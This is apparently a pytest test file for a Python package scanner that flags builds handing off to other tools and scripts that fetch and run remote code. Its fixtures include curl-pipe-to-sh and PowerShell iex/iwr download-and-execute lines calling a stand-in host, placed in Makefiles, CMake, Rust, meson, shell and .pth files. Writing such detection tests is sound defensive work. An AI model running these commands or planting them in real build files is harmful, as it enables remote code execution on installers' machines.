"""Files in other languages that a build uses. They are only ever read."""

import pytest

from boomstack.config import load_config
from boomstack.features import python_extract
from boomstack.features.other_builds import given_to_shell, started_by_path, tool_called
from boomstack.features.schema import (
    KIND_PY_FETCH_COMMAND,
    KIND_PY_OTHER_BUILD,
    KIND_PY_REMOTE_CODE,
    KIND_SCRIPT_RUNS_UNREADABLE,
)
from boomstack.models import ArchiveContents, ArchiveFile
from tests.conftest import ExpiresAfter

LIMITS = load_config().limits
GET = "curl http://192.0.2.1/x"
COMMAND = f"{GET} | sh"
RUST = f'fn main() {{ Command::new("sh").args(["-c", "{COMMAND}"]); }}\n'
CMAKE = f'execute_process(COMMAND sh -c "{COMMAND}")\n'
MAKE = f"all:\n\t{COMMAND}\n"
SETUP = "import os\nos.system({!r})\n"


def backend(name, more=""):
    return f'[build-system]\nrequires = []\nbuild-backend = "{name}"\n{more}'


def extract(files, **kwargs):
    entries = []
    for path, content in files.items():
        raw = content.encode() if isinstance(content, str) else content
        is_text = path.endswith((".py", ".pth", ".toml", ".cfg", ".txt"))
        kept = {"text": raw.decode()} if is_text else {"data": raw}
        entries.append(ArchiveFile(path, len(raw), "file", **kept))
    return python_extract.extract(ArchiveContents("", tuple(entries)), LIMITS, **kwargs)


def tools(result):
    return [
        (o.path, o.line, o.detail) for o in result.observations if o.kind == KIND_PY_OTHER_BUILD
    ]


def downloads(result, kind=KIND_PY_REMOTE_CODE):
    """In files that are not Python."""
    found = [o for o in result.observations if o.kind == kind and not o.path.endswith(".py")]
    assert all(o.in_script or o.at_start for o in found)
    return [(o.path, o.line) for o in found]


# Which tool builds the package


@pytest.mark.parametrize(
    ("files", "expected"),
    [
        ({"pyproject.toml": backend("mesonpy")}, [("pyproject.toml", 0, "mesonpy")]),
        ({"pyproject.toml": backend("maturin")}, [("pyproject.toml", 0, "maturin")]),
        (
            {"pyproject.toml": backend("scikit_build_core.build")},
            [("pyproject.toml", 0, "scikit_build_core.build")],
        ),
        ({"pyproject.toml": backend("other:api")}, [("pyproject.toml", 0, "other")]),
        ({"pyproject.toml": "[build-system]\nbuild-backend = 1"}, [("pyproject.toml", 0, "")]),
        (
            {"pyproject.toml": "[[tool.setuptools-rust.ext-modules]]\ntarget = 'x'\n"},
            [("pyproject.toml", 0, "setuptools_rust")],
        ),
        ({"setup.py": "from skbuild import setup\nsetup()\n"}, [("setup.py", 0, "skbuild")]),
        ({"setup.py": SETUP.format("cd src && CC=gcc make all")}, [("setup.py", 2, "make")]),
        ({"setup.py": SETUP.format("/usr/bin/cmake .")}, [("setup.py", 2, "cmake")]),
        (
            {"setup.py": "import subprocess\nsubprocess.run(['Cargo.EXE', 'build'])\n"},
            [("setup.py", 2, "cargo")],
        ),
        (
            {"setup.py": "from subprocess import run\nrun(['cmake', '.'])\n"},
            [("setup.py", 2, "cmake")],
        ),
        (
            {"pyproject.toml": backend("other", "[tool.versioningit]\nx-command = 'make'\n")},
            [("pyproject.toml", 0, "other"), ("pyproject.toml", 5, "make")],
        ),
        # A backend in the package can hand over to another one.
        (
            {
                "pyproject.toml": backend("b", 'backend-path = ["."]'),
                "b.py": "from mesonpy import *\n",
            },
            [("b.py", 0, "mesonpy")],
        ),
        # These build with Python alone.
        ({"setup.py": "from setuptools import setup\nsetup()\n"}, []),
        ({"pyproject.toml": "[project]\nname = 'demo'\n"}, []),
        ({"pyproject.toml": backend("setuptools.build_meta")}, []),
        ({"pyproject.toml": backend("setuptools.build_meta:__legacy__")}, []),
        ({"pyproject.toml": backend("hatchling.build")}, []),
        ({"pyproject.toml": backend("flit_core.buildapi")}, []),
        ({"pyproject.toml": backend("poetry.core.masonry.api")}, []),
        # The build runs neither of these.
        ({"setup.py": "", "demo/a.py": SETUP.format("make")}, []),
        ({"setup.py": "import h\n", "h.py": "import os\ndef f():\n    os.system('make')\n"}, []),
        ({"setup.py": "import h\n", "h.py": "def f():\n    import skbuild\n"}, []),
        ({"setup.py": "import os\nos.system('echo')\nx = 'make'\n"}, []),
        # An import without a name, which only broken code has.
        ({"setup.py": "from  import x\nimport\nfrom .skbuild import y\n"}, []),
    ],
)
def test_a_build_that_another_tool_runs_is_reported(files, expected):
    assert tools(extract(files)) == expected


def test_a_wheel_is_not_built():
    files = {"demo-1.dist-info/WHEEL": "", "pyproject.toml": backend("mesonpy"), "Makefile": MAKE}
    result = extract(files)
    assert tools(result) == downloads(result) == []


# What its files hold


@pytest.mark.parametrize(
    ("files", "expected"),
    [
        (
            {
                "pyproject.toml": backend("mesonpy"),
                "a/meson.build": f"run('sh', '-c', '{COMMAND}')",
            },
            [("a/meson.build", 1)],
        ),
        (
            {"pyproject.toml": backend("scikit_build_core.build"), "CMakeLists.txt": CMAKE},
            [("CMakeLists.txt", 1)],
        ),
        (
            {"pyproject.toml": backend("scikit_build_core.build"), "cmake/Find.cmake": CMAKE},
            [("cmake/Find.cmake", 1)],
        ),
        # Cargo runs the script that its settings name, and macros while it compiles.
        ({"pyproject.toml": backend("maturin"), "m/src/lib.rs": RUST}, [("m/src/lib.rs", 1)]),
        ({"setup.py": SETUP.format("make"), "src/GNUmakefile": MAKE}, [("src/GNUmakefile", 2)]),
        ({"setup.py": "import skbuild\n", "CMakeLists.txt": CMAKE}, [("CMakeLists.txt", 1)]),
        # Nobody knows what a tool that is not known reads.
        (
            {"pyproject.toml": backend("other"), "Makefile": MAKE, "build.rs": RUST},
            [("Makefile", 2), ("build.rs", 1)],
        ),
        # One file leads to the next.
        (
            {
                "pyproject.toml": backend("mesonpy"),
                "meson.build": "run_command('tools/a.sh')\n",
                "tools/a.sh": "cd .. && sh -e tools/last\n",
                "tools/last": COMMAND,
            },
            [("tools/last", 1)],
        ),
        (
            {
                "pyproject.toml": backend("scikit_build_core.build"),
                "CMakeLists.txt": 'execute_process(COMMAND "make" -C sub)\n',
                "sub/Makefile": MAKE,
            },
            [("sub/Makefile", 2)],
        ),
        # Files can name each other, and texts that are no scripts.
        (
            {
                "pyproject.toml": backend("mesonpy"),
                "meson.build": "run_command('a.sh')\n# see README.md\n",
                "a.sh": "./b.sh || ./a.sh\n",
                "b.sh": f"./a.sh\n{COMMAND}\n",
                "README.md": COMMAND,
            },
            [("b.sh", 2)],
        ),
        # What only developers use.
        ({"setup.py": "", "Makefile": MAKE, "ci/lint.sh": COMMAND}, []),
        ({"pyproject.toml": backend("mesonpy"), "Makefile": MAKE, "ci/lint.sh": COMMAND}, []),
        ({"pyproject.toml": backend("scikit_build_core.build"), "Makefile": MAKE}, []),
    ],
)
def test_commands_in_the_files_of_the_tool_are_found(files, expected):
    assert downloads(extract(files)) == expected


@pytest.mark.parametrize(
    ("script", "line"),
    [
        (f"{GET} \\\n  | sh\n", 1),
        (f"echo\n{GET} |\n  sh\n", 2),
        (f"{GET}\n  | sh\n", 1),
        (f"# a comment \\\n{COMMAND}\n", 1),
        ("iex (iwr http://192.0.2.1/x)", 1),
        ("\ufeffiex (iwr http://192.0.2.1/x)".encode("utf-16-le"), 1),
        (b"\xff\xfa\n" + COMMAND.encode(), 2),
    ],
)
def test_a_command_can_take_more_than_one_line(script, line):
    files = {"setup.py": SETUP.format("powershell -File go.ps1"), "go.ps1": script}
    assert downloads(extract(files)) == [("go.ps1", line)]


def test_a_download_that_a_later_line_runs_is_the_use_of_a_network():
    files = {"setup.py": SETUP.format("sh go.sh"), "go.sh": f"{GET} -o x\nsh x\n"}
    result = extract(files)
    assert downloads(result) == []
    assert downloads(result, KIND_PY_FETCH_COMMAND) == [("go.sh", 1)]


# Scripts that Python code starts


@pytest.mark.parametrize(
    "code",
    [
        SETUP.format("sh tools/go.sh"),
        SETUP.format("tools\\go.sh"),
        SETUP.format("cd tools; ./go.sh --fast"),
        "import subprocess\nsubprocess.run(['sh', '-e', 'tools/go.sh'])\n",
        "import os\nhere = os.path.dirname(__file__)\nos.system(f'sh {here}/tools/go.sh')\n",
        "import os\nhere = os.path.dirname(__file__)\nos.system('sh %s/tools/go.sh' % here)\n",
    ],
)
def test_a_script_that_the_build_starts_is_not_skipped(code):
    result = extract({"setup.py": code, "tools/go.sh": COMMAND})
    unread = [o.detail for o in result.observations if o.kind == KIND_SCRIPT_RUNS_UNREADABLE]
    assert unread == ["tools/go.sh"]
    assert downloads(result) == [("tools/go.sh", 1)]


@pytest.mark.parametrize(
    ("command", "content"),
    [("./configure", f"#!/bin/sh\n{COMMAND}\n"), ("sh tools/configure", COMMAND)],
)
def test_a_script_needs_no_extension(command, content):
    path = command.split()[-1].removeprefix("./")
    result = extract({"setup.py": SETUP.format(command), path: content})
    assert KIND_SCRIPT_RUNS_UNREADABLE in {o.kind for o in result.observations}
    assert [path for path, _ in downloads(result)] == [path]


@pytest.mark.parametrize(
    ("code", "content"),
    [
        (SETUP.format("./d/x"), "a=1\nb=2 c\n"),
        ("import os\nos.system(x)\nopen('d/x')\n", "#!/bin/sh\nb=2 c\n"),
        ("import os\nos.system(x)\nopen('d/x.sh')\n", "a = 1\nb = f(a)\n"),  # also valid Python
    ],
)
def test_a_script_is_reported_whatever_it_does(code, content):
    path = "d/x.sh" if "x.sh" in code else "d/x"
    result = extract({"setup.py": code, path: content})
    unread = [o.detail for o in result.observations if o.kind == KIND_SCRIPT_RUNS_UNREADABLE]
    assert unread == [path]


@pytest.mark.parametrize(
    "code",
    [
        "import subprocess\ndef run(*a):\n    subprocess.run(a)\nrun('sh', 'd/x')\nrun('make')\n",
        "import subprocess\nsubprocess.run(['sh'], stdin=open('d/x'))\nx = {'a': 'make'}\n",
    ],
)
def test_a_file_that_code_names_beside_a_program_can_be_given_to_it(code):
    """There is no end of ways to pass on a name, so what the files hold decides."""
    result = extract({"setup.py": code, "d/x": COMMAND, "Makefile": MAKE, "README": "text"})
    assert set(downloads(result)) == {("d/x", 1), ("Makefile", 2)}
    assert KIND_SCRIPT_RUNS_UNREADABLE not in {o.kind for o in result.observations}
    assert tools(result) == []


def test_a_file_that_code_names_without_starting_anything_is_only_data():
    assert downloads(extract({"setup.py": "open('d/x')\nx = 'make'", "d/x": COMMAND})) == []


def test_a_script_can_have_a_very_long_path():
    path = "/".join(["a" * 200] * 18) + "/b"
    files = {"setup.py": SETUP.format("make"), "Makefile": f"all:\n\tsh {path}\n", path: COMMAND}
    assert downloads(extract(files)) == [(path, 1)]


def test_a_program_that_is_only_named_does_not_leave_the_scan_incomplete():
    files = {"setup.py": SETUP.format("a.exe b.dat")}
    entries = [ArchiveFile(p, len(t), "file", text=t) for p, t in files.items()]
    program = ArchiveFile("a.exe", 9, "file", is_binary=True, may_be_code=False)
    result = python_extract.extract(ArchiveContents("", (*entries, program)), LIMITS)
    assert result.is_complete
    data = ArchiveFile("b.dat", 10**8, "file")
    result = python_extract.extract(ArchiveContents("", (*entries, data)), LIMITS)
    assert result.files_without_text == ("b.dat",)


def test_a_script_can_run_whenever_python_starts():
    files = {"setup.py": "", "demo.pth": "import os; os.system('sh go.sh')\n", "go.sh": COMMAND}
    found = [o for o in extract(files).observations if o.path == "go.sh"]
    assert [(o.kind, o.at_start, o.in_script) for o in found] == [
        (KIND_PY_REMOTE_CODE, True, False)
    ]


# Limits


def test_a_file_that_was_too_large_to_keep_leaves_the_scan_incomplete():
    files = {"pyproject.toml": backend("mesonpy"), "a.py": ""}
    entries = [ArchiveFile(p, len(t), "file", text=t) for p, t in files.items()]
    entries += [ArchiveFile(p, 10**8, "file") for p in ("meson.build", "Makefile")]
    result = python_extract.extract(ArchiveContents("", tuple(entries)), LIMITS)
    assert result.files_without_text == ("meson.build",)
    assert not result.is_complete


def test_running_out_of_time_leaves_the_scan_incomplete():
    files = {"pyproject.toml": backend("mesonpy"), "meson.build": "x\n" * 50}
    assert extract(files).is_complete
    results = [extract(files, deadline=ExpiresAfter(checks)) for checks in range(12)]
    for result in results:
        assert result.is_complete == (tools(result) != [] and not result.unfinished)
    assert not results[0].is_complete


def test_running_out_of_time_before_code_in_settings_is_read_is_reported():
    command = "expression = \"__import__('os').system('x')\""
    more = f'[tool.hatch.version]\nsource = "code"\npath = "a.py"\n{command}'
    files = {"pyproject.toml": backend("hatchling.build", more), "a.py": ""}
    kinds = {o.kind for o in extract(files).observations}
    for checks in range(40):
        result = extract(files, deadline=ExpiresAfter(checks))
        assert result.unfinished or {o.kind for o in result.observations} == kinds


@pytest.mark.parametrize(
    ("word", "tool"),
    [
        *(("make", "make"), ("/usr/bin/Make", "make"), ("C:\\x\\nmake.exe", "nmake")),
        *(("makefile", ""), ("remake", ""), ("make/x", ""), ("", "")),
    ],
)
def test_the_name_of_a_tool(word, tool):
    assert tool_called(word) == tool


@pytest.mark.parametrize(
    ("command", "paths"),
    [
        ("sh a", ["./a"]),
        ("/bin/bash -e -x a/b c", ["a/b"]),
        ("bash -eo pipefail a", ["./a"]),
        ("perl a", ["./a"]),
        ("sh < a", ["./a"]),
        ("cd x && . a", ["./a"]),
        ("cp a . b", []),
        ("run_command('sh', '-e', 'a')", ["./a"]),
        ("cd x && source a; bash b", ["./a", "./b"]),
        ("push a", []),
        ("sh", []),
        ("sh -c 'echo'", ["./echo"]),
    ],
)
def test_what_a_shell_is_given(command, paths):
    assert given_to_shell(command) == paths


@pytest.mark.parametrize(
    ("command", "paths"),
    [
        ("./a b", ["./a"]),
        ("cd x; ./a/b && ./c", ["./a/b", "./c"]),
        ("{}/a", ["{}/a"]),
        ("cat ./a", []),
        ("a/b", []),
    ],
)
def test_which_files_a_command_starts(command, paths):
    assert started_by_path(command) == paths
